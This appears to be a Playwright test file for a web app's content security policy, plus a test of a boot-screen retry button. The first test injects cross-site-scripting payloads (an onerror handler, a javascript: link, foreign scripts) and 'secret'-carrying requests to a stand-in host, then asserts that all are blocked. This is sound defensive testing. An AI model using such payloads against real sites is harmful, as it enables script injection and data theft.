import { test as plain } from '@playwright/test';
import { expect, onboard, refusals } from './fixtures';

/** The page may run only its own code and talk only to its own services (vite.config.ts, contentPolicy). */
plain('code that isn’t ours does not run, and nothing is sent to a stranger', async ({ page }) => {
  const strangers: string[] = [];
  await page.route(/stranger\.test/, (r) => { strangers.push(r.request().url()); return r.fulfill({ body: 'window.taken = 1', contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' } }); });
  await onboard(page);
  const refused = refusals(page);
  const taken = await page.evaluate(async () => {
    const box = document.createElement('div');
    document.body.append(box);
    // As if a mistake let HTML from someone else onto the page.
    box.innerHTML = '<img src="/nothing.png" onerror="window.taken = 1"><img src="https://stranger.test/?secret=1"><iframe src="https://stranger.test/frame"></iframe><a id="link" href="javascript:window.taken=1">x</a>';
    for (const make of [{ src: 'https://stranger.test/code.js' }, { textContent: 'window.taken = 1' }]) document.body.append(Object.assign(document.createElement('script'), make));
    (box.querySelector('#link') as HTMLElement).click();
    const sent = await fetch('https://stranger.test/?secret=2').then(() => true, () => false);
    await new Promise((done) => { setTimeout(done, 500); });
    return { sent, taken: 'taken' in window };
  });
  expect(taken).toEqual({ sent: false, taken: false });
  expect(strangers).toEqual([]);
  expect(refused.length).toBeGreaterThanOrEqual(5);
});

plain('if the app’s code is missing, the button on the start screen still works', async ({ page }) => {
  let broken = true;
  await page.route(/\/assets\/index-.*\.js$/, (r) => (broken ? r.abort() : r.continue()));
  await page.goto('/');
  const again = page.locator('#boot button');
  await expect(again).toBeVisible();
  broken = false;
  await again.click();
  await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
});
